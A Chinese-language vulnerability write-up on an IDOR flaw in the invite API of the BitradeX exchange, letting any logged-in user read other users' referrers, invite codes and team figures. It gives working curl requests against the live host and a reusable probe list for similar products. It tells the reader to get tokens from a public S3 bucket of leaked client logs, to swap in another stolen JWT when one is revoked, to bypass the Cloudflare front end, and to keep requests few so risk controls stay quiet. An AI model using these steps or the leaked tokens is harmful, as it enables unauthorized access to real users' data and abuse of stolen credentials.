# BitradeX /v1/invite/* userId 水平越权（IDOR）

## 一句话
邀请模块的 `userId` 查询参数由客户端完全控制、服务端未与当前登录身份做一致性校验，
任意已登录用户可读**任意 uid** 的上级邀请人关系、邀请码、团队规模与业绩。

## 影响面
- `/v1/invite/public/invite/direct/father_v2` → 他人上级 `fatherId` / `fatherInvCode`（关系图谱）
- `/v1/invite/team/get/info` → 他人团队 `totalNum`、业绩等
- 危害：用户关系图谱泄露、返佣结构可被测绘 → 拉新/返佣欺诈、定向社工、竞对情报。medium。
- 非高危面：未发现写接口，不能改他人上级或邀请码，不能据此接管账户。

## 前置条件
1. 任意一个有效用户 accessToken（JWT），普通用户即可，无需任何特权。
2. 本靶标的 token 有现成泄露源：公开 S3 桶 `app/user/rpt/*.zip` 日志包里带 `Bearer <JWT>`
   （见同靶标条目 `公开-s3-桶内客户端日志导出包泄露-accesstoken-交易所用户账户批量接管`）。
3. 直连 `app.bitradex.ai` 源站，带 `--noproxy '*'`。

## 复现

### 1) 读他人上级邀请人关系
```bash
TOKEN='<REDACTED>'
curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
  "https://app.bitradex.ai/v1/invite/public/invite/direct/father_v2?userId=<OTHER_UID>"
```
实测响应（HTTP 200）：
```json
{"code":0,"msg":"Success.","data":{"userId":"<OTHER_UID>","fatherId":"...","fatherInvCode":"..."}}
```
关键点：`data.userId` 原样等于传入的 `<OTHER_UID>`，不是 token 持有者自己的 uid。

### 2) 读他人团队规模/业绩
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
  "https://app.bitradex.ai/v1/invite/team/get/info?userId=<OTHER_UID>"
```
实测：
- `?userId=82862515938` → `{"code":0,"data":{"userId":"82862515938","totalNum":15,...}}`
- 不传 userId（= 自己）→ `totalNum: 2`
- 传不存在的 `11111111111` → `code:0`、数据全 0、但仍以 `11111111111` 回显

## 判据（三态对照，缺一不可）
| 请求 | 期望（存在 IDOR） |
|---|---|
| ?userId=<自己 uid> | 正常自有数据 |
| ?userId=<他人 uid> | 返回**他人** uid 的数据，且数值不同 |
| ?userId=<不存在 uid> | 200/code=0，数据为空但回显该 uid ⇒ 服务端确实按参数查库 |

若三者返回完全一致 → 参数被忽略，**不存在 IDOR**，别报。

## 排除"网关统一行为"
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
  "https://app.bitradex.ai/v1/spot/balance/balance/bills?userId=<OTHER_UID>"
```
该接口忽略 `userId`、只返回 token 持有者自己的账单 ⇒ 越权是 invite 模块的鉴权缺口，
而非网关把参数丢掉/统一改写。

## 失败排查
- 401 / code!=0：token 过期或已被吊销，换日志包里另一条 JWT。
- 全 403/444：走了 www 域名或 Cloudflare 前置，改直连 app.bitradex.ai。
- 对照两边全 0：拿新注册空团队账号当对照会看不出差异，换日志包里有真实团队的 uid。
- 响应被代理缓存/篡改：加 `--noproxy '*'`。
- 批量遍历会触发风控并可能连带封 token，测 2~3 个 uid 取证即可。

## 探测路径清单（同类产品复用）
```
/v1/invite/public/invite/direct/father_v2?userId=
/v1/invite/team/get/info?userId=
/v1/invite/public/invite/direct?userId=
/v1/invite/team/list?userId=
```
凡是"邀请/推荐/团队/代理/分销"模块里出现 `userId`/`uid`/`inviterId` 且返回值里带该 id，
一律按本三态对照法验证。
